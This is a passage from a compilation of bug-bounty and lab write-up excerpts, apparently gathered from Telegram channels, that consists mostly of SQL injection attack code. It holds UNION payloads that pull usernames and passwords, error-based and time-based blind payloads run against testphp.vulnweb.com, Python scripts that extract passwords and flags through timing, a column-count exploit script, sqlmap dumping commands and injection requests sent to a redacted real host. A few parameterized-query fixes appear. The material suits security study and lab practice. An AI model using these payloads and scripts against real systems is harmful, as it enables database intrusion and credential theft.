  MySQL                  UNION SELECT @@version,2,3--
PostgreSQL               UNION SELECT version(),2,3--
  MSSQL                  UNION SELECT @@version,2,3--
 Oracle                  UNION SELECT banner,NULL FROM v$version--
```

## 72. *How I Find SQL Injection Vulnerabilities: My Bug Bounty Hunting Manual Testing Methodology*
- Source: `telegram writeups (verbatim excerpts)`

```
# Step 1: Capture the exact request
sqlmap -r request.txt --batch --level 3 --risk 2
# Step 2: Specify the parameter
sqlmap -u "https://target.com/product?id=1" -p id --batch
# Step 3: For blind, use time-based techniques
sqlmap -u "https://target.com/product?id=1" --technique=T --time-sec=2
# Step 4: Dump data only if confirmed
sqlmap -u "https://target.com/product?id=1" --dbs --batch
```

## 73. *How I Find SQL Injection Vulnerabilities: My Bug Bounty Hunting Manual Testing Methodology*
- Source: `telegram writeups (verbatim excerpts)`

```
Tool                                     Purpose
---------                                -------------
Burp Suite Pro                  Intercept, Repeater, Intruder
sqlmap                             Automated exploitation
ffuf                                 Parameter fuzzing
waybackurls / gau                Historical URL collection
gf                              Pattern matching for params
httpx                              Probing live endpoints
notify                              Alerting on findings
```

## 74. How I found +100 Reflected Cross Site Scripting & SQL Injection on an Private Hackerone Bug bounty Program
- Source: `telegram writeups (verbatim excerpts)`

```
for URL in $(</root/recon/target/httpx); do (python3 paramspider.py -d "${URL}");
done;
```

## 75. How I found +100 Reflected Cross Site Scripting & SQL Injection on an Private Hackerone Bug bounty Program
- Source: `telegram writeups (verbatim excerpts)`

```
for URL in $(</root/recon/target/200_urls.txt); do (python3 paramspider.py -d "${URL}");
done
```

## 76. SQL Injection Part 2
- Source: `telegram writeups (verbatim excerpts)`

```
import time
TIME_THRESHOLD = 1.5
def test_password(prefix):
    """Send a request and check if response time indicates a match."""
    payload = f"' or 1=(select SLEEP(2) from users where username = 'ben' and password LIKE '{prefix}%');--"
    
    start_time = time.time()
    response = requests.get(URL + payload)
    elapsed_time = time.time() - start_time
    
    return elapsed_time > TIME_THRESHOLD
```

## 77. SQL Injection Part 2
- Source: `telegram writeups (verbatim excerpts)`

```
import requests
import string
import time
# Target endpoint
# URL = "https://15fc8244.eu2.ctfio.com/?email=" # CHANGE TARTGET URL!
# Character set: lowercase letters
# CHARSET = "abcdefghijklmnopqrstuvwxyz"
CHARSET = string.ascii_letters + string.digits + "{}"
# Sleep time threshold (should be slightly higher than SLEEP value)
TIME_THRESHOLD = 1.5  # Slightly above 2 seconds to detect a delay
def test_password(prefix):
    """Send a request and check if response time indicates a match."""
    payload = f"test@test.com' or 1=(select SLEEP(2) from users where username = 'ben' and password LIKE '{prefix}%');--"
    
    start_time = time.time()
    response = requests.get(URL + payload)
    elapsed_time = time.time() - start_time
    return elapsed_time > TIME_THRESHOLD  # If response time > 1.5s, the prefix is correct
def brute_force_password():
    """Extract the password character by character."""
    password = ""
    while True:
        found = False
        for char in CHARSET:
            test_prefix = password + char
            print(f"[*] Testing: {test_prefix}")
            if test_password(test_prefix):
                password += char
                print(f"[+] Found: {password}")
                found = True
                break  # Move to the next character
        
        if not found:
            print(f"[!] Password fully extracted: {password}")
            break
    return password
# Start the attack
brute_force_password()
```

## 78. SQL Injection Part 2
- Source: `telegram writeups (verbatim excerpts)`

```
import requests
import time
import string
URL = "https://guo45gn4.eu2.ctfio.com/"
HEADERS = {
    "Host": "guo45gn4.eu2.ctfio.com",
    "User-Agent": "Chrome"
}
CHARSET = "flag{}" + string.ascii_letters + string.digits
FLAG = ""
DELAY_THRESHOLD = 1.0  # Sekunden, um Zeitverzögerung zu erkennen
```

## 79. SQL Injection Part 2
- Source: `telegram writeups (verbatim excerpts)`

```
def test_char(prefix, char):
    payload = f"',(select sleep(1) from flag where flag like '{prefix + char}%'), '');-- "
    data = {"name": payload, "email": "", "message": ""}
    start_time = time.time()
    requests.post(URL, headers=HEADERS, data=data)
    return (time.time() - start_time) >= DELAY_THRESHOLD
```

## 80. SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
SELECT * from customers
SELECT ID, firstname from customers
SELECT ID, firstname from customers WHERE ID=1
SELECT ID, firstname from customers WHERE firstname LIKE 'b%'
SELECT ID, firstname from customers WHERE firstname LIKE 'b%' and  ID > 2
SELECT * from customers ORDER BY ID ASC
SELECT * from customers ORDER BY ID DESC
SELECT * from customers LIMIT 1
SELECT * from customers limit 1,1
SELECT email from customers UNION SELECT email from suppliers
```

## 81. UNION Tabanlı SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
UNION SELECT 1,2,3,4,5,6,table_name,8,9,10,11,12,13 FROM information_schema.tables WHERE table_schema = database;
UNION SELECT 1,2,3,4,5,6,column_name,8,9,10,11,12,13 FROM information_schema.columns WHERE table_name = '{veri tabanı ismi}'
```

## 82. SQL Injection Nedir, Nasıl Engellenir?
- Source: `telegram writeups (verbatim excerpts)`

```
uName = getRequestString("username");
uPass = getRequestString("userpassword");
sql = 'SELECT * FROM Users WHERE Name ="' + uName + '" AND 
Pass ="' + uPass + '"'
```

## 83. SQL Injection Nedir, Nasıl Engellenir?
- Source: `telegram writeups (verbatim excerpts)`

```
def getSafeInput(prompt):
 value = input(prompt)
 return html.escape(value)
def getSafePassword(prompt):
 value = input(prompt)
 return html.escape(value).encode("utf-8")
uName = getSafeInput("Kullanıcı adı: ")
uPass = getSafePassword("Şifre: ")
nameRegex = re.compile(r"^[A-Za-z0-9_-]{3,20}$")
passRegex = re.compile(r"^(?=.*\d)(?=.*[a-z])(?=.*[A-Z]).{8,}$")
if not nameRegex.match(uName):
 print("Not Valid!")
 exit()
if not passRegex.match(uPass):
 print("Not Valid!")
 exit()
sql = 'SELECT * FROM Users WHERE Name = ? AND Pass = ?'
params = (uName, uPass)
```

## 84. SQL Injection Attack, Listing the Database Contents on Non-Oracle Databases
- Source: `telegram writeups (verbatim excerpts)`

```
-- Original payload
' ORDER BY 1 --
-- URL encoded
'+ORDER+BY+1+--
```

## 85. SQL Injection Attack, Listing the Database Contents on Non-Oracle Databases
- Source: `telegram writeups (verbatim excerpts)`

```
-- Original payload
' ORDER BY 2--
-- URL encoded
'+ORDER+BY+2+--
```

## 86. SQL Injection Attack, Listing the Database Contents on Non-Oracle Databases
- Source: `telegram writeups (verbatim excerpts)`

```
-- Original payload
' ORDER BY 3--
-- URL encoded
'+ORDER+BY+3+--
```

## 87. SQL Injection Attack, Listing the Database Contents on Non-Oracle Databases
- Source: `telegram writeups (verbatim excerpts)`

```
-- Original payload
' UNION SELECT 'Marduk','James'--
-- URL encoded
'+UNION+SELECT+'Marduk','James'--
```

## 88. SQL Injection Attack, Listing the Database Contents on Non-Oracle Databases
- Source: `telegram writeups (verbatim excerpts)`

```
-- Original payload
' UNION SELECT @@version,'James'--
-- OR
' UNION SELECT @@version,NULL--
-- URL encoded
'+UNION+SELECT+%40%40version,'James'--
-- OR
'+UNION+SELECT+%40%40version,NULL--
```

## 89. SQL Injection Attack, Listing the Database Contents on Non-Oracle Databases
- Source: `telegram writeups (verbatim excerpts)`

```
-- Original payload
' UNION SELECT version(),'Marduk'--
-- URL encoded
'+UNION+SELECT+version(),'Marduk'--
```

## 90. SQL Injection Attack, Listing the Database Contents on Non-Oracle Databases
- Source: `telegram writeups (verbatim excerpts)`

```
-- Original
SELECT * FROM information_schema.tables
-- 2 columns, table_name and 'Marduk', take place of *
-- You can also use NULL instead of a string like 'Marduk'
' UNION SELECT table_name,'Marduk' FROM information_schema.tables--
-- URL encoded
'+UNION+SELECT+table_name,'Marduk'+FROM+information_schema.tables--
```

## 91. SQL Injection Attack, Listing the Database Contents on Non-Oracle Databases
- Source: `telegram writeups (verbatim excerpts)`

```
-- Original
SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'
-- 2 columns, column_name and 'Marduk', take place of *
-- You can also use NULL instead of a string like 'Marduk'
-- Remember to replace 'TABLE-NAME-HERE' with your exact table name
' UNION SELECT column_name,'Marduk' FROM information_schema.columns WHERE table_name = 'users_zqdiez'--
-- URL encoded
'+UNION+SELECT+column_name,'Marduk'+FROM+information_schema.columns+WHERE+table_name+%3d+'users_zqdiez'--
```

## 92. SQL Injection Attack, Listing the Database Contents on Non-Oracle Databases
- Source: `telegram writeups (verbatim excerpts)`

```
-- Simple SELECT query
SELECT * FROM table-name
-- Input our found info
-- Remember your column and table names will be different
' UNION SELECT username_zgglyq, password_wibgme FROM users_zqdiez--
-- URL encoded
'+UNION+SELECT+username_zgglyq,+password_wibgme+FROM+users_zqdiez--
```

## 93. SQL Injection UNION Attack, Retrieving Data from Other Tables
- Source: `telegram writeups (verbatim excerpts)`

```
-- Original payload
' UNION SELECT NULL, NULL --
-- URL encoded payload
'+UNION+SELECT+NULL,+NULL+--
```

## 94. SQL Injection UNION Attack, Retrieving Data from Other Tables
- Source: `telegram writeups (verbatim excerpts)`

```
-- Our payload
' UNION SELECT 'M4rduk', 'James' --
-- URL encoded payload
'+UNION+SELECT+'M4rduk',+'James'+--
```

## 95. SQL Injection UNION Attack, Retrieving Data from Other Tables
- Source: `telegram writeups (verbatim excerpts)`

```
-- Original payload
SELECT version()
-- Our payload
' UNION SELECT version(), 'M4rduk' --
-- URL encoded payload
'+UNION+SELECT+version(),+'M4rduk'+--
```

## 96. SQL Injection UNION Attack, Retrieving Data from Other Tables
- Source: `telegram writeups (verbatim excerpts)`

```
-- Original payload
SELECT * FROM information_schema.tables
--Our payload
' UNION SELECT table_name, NULL FROM information_schema.tables --
-- URL encoded payload
'+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables+--
```

## 97. SQL Injection UNION Attack, Retrieving Data from Other Tables
- Source: `telegram writeups (verbatim excerpts)`

```
-- Original payload
SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'
--Our payload
' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name = 'users' --
-- URL encoded payload
'+UNION+SELECT+column_name,+NULL+FROM+information_schema.columns+WHERE+table_name+%3d+'users'+--
```

## 98. SQL Injection UNION Attack, Retrieving Data from Other Tables
- Source: `telegram writeups (verbatim excerpts)`

```
-- Original payload
' UNION SELECT username, password FROM users --
-- URL encoded payload
'+UNION+SELECT+username,+password+FROM+users+--
```

## 99. SQL Injection UNION Attack, Retrieving Multiple Values in a Single Column
- Source: `telegram writeups (verbatim excerpts)`

```
-- Here is how the payloads will look
' UNION SELECT NULL --
' UNION SELECT NULL, NULL --
' UNION SELECT NULL, NULL, NULL --
```

## 100. SQL Injection UNION Attack, Retrieving Multiple Values in a Single Column
- Source: `telegram writeups (verbatim excerpts)`

```
-- Our first payload
' UNION SELECT NULL --
-- URL encoded
'+UNION+SELECT+NULL+--
  -- OR
'%20UNION%20SELECT%20NULL%2c%20--
```

## 101. SQL Injection UNION Attack, Retrieving Multiple Values in a Single Column
- Source: `telegram writeups (verbatim excerpts)`

```
-- Our payload
' UNION SELECT NULL, NULL --
-- URL encoded
'+UNION+SELECT+NULL,+NULL+--
  -- OR
'%20UNION%20SELECT%20NULL%2c%20NULL%20--
```

## 102. SQL Injection UNION Attack, Retrieving Multiple Values in a Single Column
- Source: `telegram writeups (verbatim excerpts)`

```
-- Our payload
' UNION SELECT 'M4rduk', NULL --
-- URL encoded
'+UNION+SELECT+'M4rduk',+NULL+--
  -- OR
'%20UNION%20SELECT%20'M4rduk'%2c%20NULL%20--
```

## 103. SQL Injection UNION Attack, Retrieving Multiple Values in a Single Column
- Source: `telegram writeups (verbatim excerpts)`

```
-- Our payload
' UNION SELECT NULL, 'M4rduk' --
-- URL encoded
'+UNION+SELECT+NULL,+'M4rduk'+--
  -- OR
'%20UNION%20SELECT%20NULL%2c%20'M4rduk'%20--
```

## 104. SQL Injection UNION Attack, Retrieving Multiple Values in a Single Column
- Source: `telegram writeups (verbatim excerpts)`

```
-- To retrieve username:
' UNION SELECT NULL, username FROM users --
-- To retrieve password
' UNION SELECT NULL, password FROM users --
```

## 105. SQL Injection UNION Attack, Retrieving Multiple Values in a Single Column
- Source: `telegram writeups (verbatim excerpts)`

```
-- Our payload
' UNION SELECT NULL, username||password FROM users --
--URL encoded
'%20UNION%20SELECT%20NULL%2c%20username%7c%7cpassword%20FROM%20users%20--
```

## 106. SQL Injection UNION Attack, Retrieving Multiple Values in a Single Column
- Source: `telegram writeups (verbatim excerpts)`

```
-- Our payload
' UNION SELECT NULL, username||'<-->'||password FROM users --
-- URL encoded
'%20UNION%20SELECT%20NULL%2c%20username%7c%7c'%3c--%3e'%7c%7cpassword%20FROM%20users%20--
```

## 107. SQL Injection Vulnerability in WHERE Clause Allowing Retrieval of Hidden Data
- Source: `telegram writeups (verbatim excerpts)`

```
-- Example query.
SELECT * FROM tvs WHERE price BETWEEN 500 AND 1000;
```

## 108. SQL Injection Vulnerability in WHERE Clause Allowing Retrieval of Hidden Data
- Source: `telegram writeups (verbatim excerpts)`

```
-- Our complete little payload
'+OR+1=1--
```

## 109. Visible Error-Based SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
-- Payload
your-trackingid-cookie' AND CAST((SELECT 1) AS int) --
```

## 110. Visible Error-Based SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
-- Modified payload
your-trackingid-cookie' AND 1=CAST((SELECT 1) AS int) --
```

## 111. Visible Error-Based SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
-- Trying to retrieve usernames from the table users.
your-trackingid-cookie' AND 1=CAST((SELECT username FROM users) AS int) --
```

## 112. Visible Error-Based SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
-- LIMIT results to just 1 row
' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int) --
```

## 113. Visible Error-Based SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
-- Final payload
' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int) --
```

## 114. **what’s session scopes**
- Source: `telegram writeups (verbatim excerpts)`

```
GET /dashboard/Users/ HTTP/1.1
Host: schoolbob.example.com
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Cookie:  _Session=[BobSession]; _ga_HG5D8M5XVV=GS1.1.1691547505.1.1.1691548585.0.0.0;
sec-ch-ua: "Google Chrome";v="117", "Not;A=Brand";v="8", "Chromium";v="117"
sec-ch-ua-mobile: ?0
sec-gpc: 1
```

## 115. **what’s session scopes**
- Source: `telegram writeups (verbatim excerpts)`

```
GET /dashboard/Users/ HTTP/1.1
Host: schooljohn.example.com
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Cookie:  _Session=[BobSession]; _ga_HG5D8M5XVV=GS1.1.1691547505.1.1.1691548585.0.0.0;
sec-ch-ua: "Google Chrome";v="117", "Not;A=Brand";v="8", "Chromium";v="117"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
sec-gpc: 1
```

## 116. Understanding SQL Injection: A Deep Dive into One of the Most Common Web Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
$stmt = $pdo->prepare('SELECT * FROM users WHERE username = :username AND password = :password');
$stmt->execute(['username' => $username, 'password' => $password]);
```

## 117. HTML Injection: Um gateway para o Cross-Site Scripting (XSS)
- Source: `telegram writeups (verbatim excerpts)`

```
Vulnerabilidade                   Sink exemplo
DOM XSS                           document.write()
Open redirection LABS             window.location
Cookie manipulation               document.cookie
JavaScript injection              eval()
Document-domain manipulation      document.domain
WebSocket-URL poisoning           WebSocket()
Link manipulation                 element.src
Web message manipulation          postMessage()
Ajax request-header manipulation  setRequestHeader()
Local file-path manipulation      FileReader.readAsText()
Client-side SQL injection         ExecuteSql()
HTML5-storage manipulation        sessionStorage.setItem()
Client-side XPath injection       document.evaluate()
Client-side JSON injection        JSON.parse()
DOM-data manipulation             element.setAttribute()
Denial of service                 RegExp()
```

## 118. Blind SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
http://testphp.vulnweb.com/product.php?pic=1 and (select length(group_concat(table_name)) = 1 from information_schema.tables where table_schema="acuart")
http://testphp.vulnweb.com/product.php?pic=1 and (select length(group_concat(table_name)) = 2 from information_schema.tables where table_schema="acuart")
...
http://testphp.vulnweb.com/product.php?pic=1 and (select length(group_concat(table_name)) = 62 from information_schema.tables where table_schema="acuart")
```

## 119. Blind SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(table_name) from information_schema.tables where table_schema="acuart") ,1 , 1)) = 97#  a
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(table_name) from information_schema.tables where table_schema="acuart") ,2 , 1)) = 114# r
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(table_name) from information_schema.tables where table_schema="acuart") ,3 , 1)) = 116# t
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(table_name) from information_schema.tables where table_schema="acuart") ,4 , 1)) = 105# i
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(table_name) from information_schema.tables where table_schema="acuart") ,5 , 1)) = 115# s
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(table_name) from information_schema.tables where table_schema="acuart") ,6 , 1)) = 116# t
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(table_name) from information_schema.tables where table_schema="acuart") ,7 , 1)) = 115# s
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(table_name) from information_schema.tables where table_schema="acuart") ,8 , 1)) = 44#  ,
```

## 120. Blind SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists") ,1 , 1)) = 97#  a
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists") ,2 , 1)) = 114# r
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists") ,3 , 1)) = 116# t
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists") ,4 , 1)) = 105# i
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists") ,5 , 1)) = 115# s
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists") ,6 , 1)) = 116# t
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists") ,7 , 1)) = 95#  _
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists") ,8 , 1)) = 105# i
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists") ,9 , 1)) = 100# d
https://testphp.vulnweb.com/product.php?pic=1 and ascii(substring( (select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists") ,10 , 1)) = 44# ,
```

## 121. Blind SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
https://testphp.vulnweb.com/product.php?pic=1 and (ascii(substring((select artist_id from artists limit 0,1),1 ,1)) = 49)
https://testphp.vulnweb.com/product.php?pic=1 and (ascii(substring((select artist_id from artists limit 1,1),1 ,1)) = 50)
https://testphp.vulnweb.com/product.php?pic=1 and (ascii(substring((select artist_id from artists limit 2,1),1 ,1)) = 51)
```

## 122. Time-based SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
http://testphp.vulnweb.com/product.php?pic=1 and sleep(5)
http://testphp.vulnweb.com/product.php?pic=1 or sleep(5)
```

## 123. Time-based SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
http://testphp.vulnweb.com/product.php?pic=1 and if(length(database()) = 1, sleep(5), 0)
http://testphp.vulnweb.com/product.php?pic=1 and if(length(database()) = 2, sleep(5), 0)
...
http://testphp.vulnweb.com/product.php?pic=1 and if(length(database()) = 6, sleep(5), 0)
```

## 124. Time-based SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
http://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring(database(), N, 1)) = 97, sleep(5), 0)  a
http://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring(database(), N, 2)) = 99, sleep(5), 0)  c
http://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring(database(), N, 3)) = 117, sleep(5), 0) u
http://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring(database(), N, 4)) = 97, sleep(5), 0)  a
http://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring(database(), N, 5)) = 114, sleep(5), 0) r
http://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring(database(), N, 6)) = 116, sleep(5), 0) t
```

## 125. Time-based SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
http://testphp.vulnweb.com/product.php?pic=1 and if((select length(group_concat(table_name)) from information_schema.tables where table_schema = 'acuart') = 1, sleep(5), 0)
http://testphp.vulnweb.com/product.php?pic=1 and if((select length(group_concat(table_name)) from information_schema.tables where table_schema = 'acuart') = 2, sleep(5), 0)
...
http://testphp.vulnweb.com/product.php?pic=1 and if((select length(group_concat(table_name)) from information_schema.tables where table_schema = 'acuart') = 62, sleep(5), 0)
```

## 126. Time-based SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(table_name) from information_schema.tables where table_schema="acuart"), 1, 1)) = 97, sleep(5), 0)  a
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(table_name) from information_schema.tables where table_schema="acuart"), 2, 1)) = 114, sleep(5), 0) r
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(table_name) from information_schema.tables where table_schema="acuart"), 3, 1)) = 116, sleep(5), 0) t 
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(table_name) from information_schema.tables where table_schema="acuart"), 4, 1)) = 105, sleep(5), 0) i
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(table_name) from information_schema.tables where table_schema="acuart"), 5, 1)) = 115, sleep(5), 0) s
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(table_name) from information_schema.tables where table_schema="acuart"), 6, 1)) = 116, sleep(5), 0) t
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(table_name) from information_schema.tables where table_schema="acuart"), 7, 1)) = 115, sleep(5), 0) s
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(table_name) from information_schema.tables where table_schema="acuart"), 8, 1)) = 44, sleep(5), 0)   ,
```

## 127. Time-based SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
https://testphp.vulnweb.com/product.php?pic=1 and if(length((select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists")) = 1, sleep(5), 0)
https://testphp.vulnweb.com/product.php?pic=1 and if(length((select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists")) = 2, sleep(5), 0)
...
https://testphp.vulnweb.com/product.php?pic=1 and if(length((select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists")) = 21, sleep(5), 0)
```

## 128. Time-based SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists"), 1, 1)) = 97, sleep(5), 0)#  a
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists"), 2, 1)) = 114, sleep(5), 0)# r
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists"), 3, 1)) = 116, sleep(5), 0)# t
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists"), 4, 1)) = 105, sleep(5), 0)# i
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists"), 5, 1)) = 115, sleep(5), 0)# s
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists"), 6, 1)) = 116, sleep(5), 0)# t
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists"), 7, 1)) = 95, sleep(5), 0)#  _
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists"), 8, 1)) = 105, sleep(5), 0)# i
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists"), 9, 1)) = 100, sleep(5), 0)# d
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select group_concat(column_name) from information_schema.columns where table_schema="acuart" and table_name="artists"), 10, 1)) = 44, sleep(5), 0)# ,
```

## 129. Time-based SQL Injection
- Source: `telegram writeups (verbatim excerpts)`

```
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select artist_id from artists limit 0, 1), 1, 1)) = 49, sleep(5), 0)
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select artist_id from artists limit 1, 1), 1, 1)) = 50, sleep(5), 0)
https://testphp.vulnweb.com/product.php?pic=1 and if(ascii(substring((select artist_id from artists limit 2, 1), 1, 1)) = 51, sleep(5), 0)
```

## 130. SQL Injection — Lab #3 SQLi UNION attack determining the number of columns returned by the query
- Source: `telegram writeups (verbatim excerpts)`

```
import requests
import sys
import argparse
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
PROXIES = {
    "http": "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080"
}
def normalize_url(url):
    if not url.startswith(("http://", "https://")):
        url = "https://" + url
    if not url.endswith("/"):
        url += "/"
    return url
def exploit_sqli_column_number(url):
    path = "filter?category=Gifts"
    for i in range(1, 50):
        sql_payload = "'+order+by+%s--" % i
        try:
            r = requests.get(
                url + path + sql_payload,
                verify=False,
                proxies=PROXIES,
                timeout=10
            )
            if "Internal Server Error" in r.text:
                return i - 1
        except requests.RequestException as e:
            print(f"[!] Request failed: {e}")
            return False
    return False
def main():
    parser = argparse.ArgumentParser(
        description="SQLi ORDER BY column count detector"
    )
    parser.add_argument("url", nargs="?", help="Target base URL")
    args = parser.parse_args()
    # Interactive fallback
    url = args.url or input("Enter target URL: ").strip()
    url = normalize_url(url)
    print("[+] Figuring out number of columns...")
    num_col = exploit_sqli_column_number(url)
    if num_col:
        print(f"[+] The number of columns is {num_col}.")
    else:
        print("[-] The SQLi attack was not successful.")
if __name__ == "__main__":
    main()
```

## 131. SQL Injection on PostgreSQL
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/ppg/Portal/GetMerchantDropdown HTTP/1.1
Host: redacted.com:20001
Content-Length: 102
Sec-Ch-Ua: 
Accept: application/json, text/plain, */*
Content-Type: application/json
Sec-Ch-Ua-Mobile: ?0
Authorization: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.5845.97 Safari/537.36
Sec-Ch-Ua-Platform: ""
Origin: https://redacted.com:10903
Sec-Fetch-Site: same-site
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://redacted.com:10903/
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
Connection: close
{"Take":1,"Skip":0,"Id":"1-2651'"}
```

## 132. SQL Injection on PostgreSQL
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/ppg/Portal/GetMerchantDropdown HTTP/1.1
Host: redacted.com:20001
Content-Length: 102
Sec-Ch-Ua: 
Accept: application/json, text/plain, */*
Content-Type: application/json
Sec-Ch-Ua-Mobile: ?0
Authorization: ..
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.5845.97 Safari/537.36
Sec-Ch-Ua-Platform: ""
Origin: https://redacted.com:10903
Sec-Fetch-Site: same-site
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://redacted.com:10903/
Accept-Encoding: gzip, deflate
Accept-Language: en-US,en;q=0.9
Connection: close
{"Take":1,"Skip":0,"Id":"1-2651' union select null, null, null, null, null;--"}
```

## 133. SQL Injection in The HTTP Custom Header
- Source: `telegram writeups (verbatim excerpts)`

```
POST /abcd/abcd
Authorization: token
Host: redacted.com
User: user.abc
Postman-Token: token
...
{body request}
```

## 134. Hello guys, today I will talk about how I’ve found a blind boolean-based SQL-injection, by manipulating url,
- Source: `telegram writeups (verbatim excerpts)`

```
payload: 76541+1-1
payload url-encoded: 76541%2B1%2D1
```

## 135. Hello guys, today I will talk about how I’ve found a blind boolean-based SQL-injection, by manipulating url,
- Source: `telegram writeups (verbatim excerpts)`

```
SELECT * FROM users where userID=76541
```

